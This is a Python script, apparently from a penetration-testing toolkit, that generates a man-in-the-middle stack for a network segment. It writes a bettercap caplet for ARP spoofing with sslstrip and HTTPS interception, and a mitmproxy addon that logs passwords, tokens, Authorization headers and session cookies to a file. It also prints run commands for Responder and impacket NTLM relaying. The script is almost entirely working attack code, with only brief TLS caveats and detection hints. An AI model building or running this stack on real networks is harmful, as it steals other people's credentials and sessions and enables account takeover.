#!/usr/bin/env python3
"""network-mitm - build the interception stack for your own lab segment.

Writes a bettercap caplet and a mitmproxy addon that captures credentials and
session cookies, prints the ARP/relay commands, and reminds you which of them
break TLS. Nothing runs automatically: you point it at your segment.
"""
import argparse
import os
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, sysinfo

CAPLET = """# bettercap caplet — sesuaikan interface dan target
set arp.spoof.fullduplex true
set arp.spoof.targets {targets}
set arp.spoof.internal true
set net.sniff.verbose true
set net.sniff.output {out}/mitm.pcap
set http.proxy.port 8080
set http.proxy.sslstrip true
set https.proxy.port 8080
set https.proxy.certificate {out}/ca.pem
arp.spoof on
net.sniff on
http.proxy on
https.proxy on
events.stream on
"""

ADDON = '''"""mitmproxy addon: log kredensial dan cookie ke JSONL."""
import json
from datetime import datetime
from mitmproxy import http

OUT = "{out}/creds.jsonl"

def _log(rec):
    rec["ts"] = datetime.now().isoformat(timespec="seconds")
    with open(OUT, "a") as f:
        f.write(json.dumps(rec) + "\\n")

def request(flow: http.HTTPFlow):
    if flow.request.method in ("POST", "PUT"):
        body = flow.request.get_text() or ""
        if any(k in body.lower() for k in ("pass", "token", "login", "email")):
            _log({{"kind": "body", "host": flow.request.host,
                   "path": flow.request.path, "body": body[:1500]}})
    auth = flow.request.headers.get("authorization")
    if auth:
        _log({{"kind": "auth", "host": flow.request.host, "header": auth[:200]}})

def response(flow: http.HTTPFlow):
    cookie = flow.response.headers.get("set-cookie")
    if cookie and any(k in cookie.lower() for k in ("session", "sid", "token", "auth")):
        _log({{"kind": "cookie", "host": flow.request.host, "cookie": cookie[:600]}})
'''

RUN = """# 1. aktifkan forwarding (kalau bukan router)
sudo sysctl -w net.ipv4.ip_forward=1
# 2. ARP spoof + sniff
sudo bettercap -iface {iface} -caplet {out}/cap
# 3. proxy transparan dengan addon
mitmproxy -p 8080 -s {out}/addon.py --set http2=true
# 4. relay NTLM (bukan TLS)
sudo responder -I {iface} -wd
sudo impacket-ntlmrelayx -tf targets.txt -smb2support -socks
"""


def run(a):
    log.banner("mitm")
    out = a.out or "mitm"
    os.makedirs(out, exist_ok=True)
    files = {"cap": CAPLET.format(targets=a.targets or "10.0.0.0/24", out=out),
             "addon.py": ADDON.format(out=out),
             "run.sh": RUN.format(iface=a.iface, out=out)}
    for name, src in files.items():
        path = os.path.join(out, name)
        open(path, "w").write(src)
        if name.endswith(".sh"):
            os.chmod(path, 0o755)
        log.ok(path)

    if a.targets:
        log.ok(f"target ARP: {a.targets}")
    log.warn("TLS: sslstrip hanya untuk HTTP; HTTPS butuh CA yang dipasang di klien "
             "atau cert pinning akan gagal")
    log.info("deteksi: ARP table ganda, gateway MAC berubah, "
             "certificate issuer asing di klien")
    if a.evidence:
        log.evidence(a.evidence, "mitm.jsonl", {"iface": a.iface, "out": out})
    return 0


def add_args(p):
    p.add_argument("--iface", default="eth0")
    p.add_argument("--targets", default="")
    p.add_argument("--out", default="")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="network_mitm", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
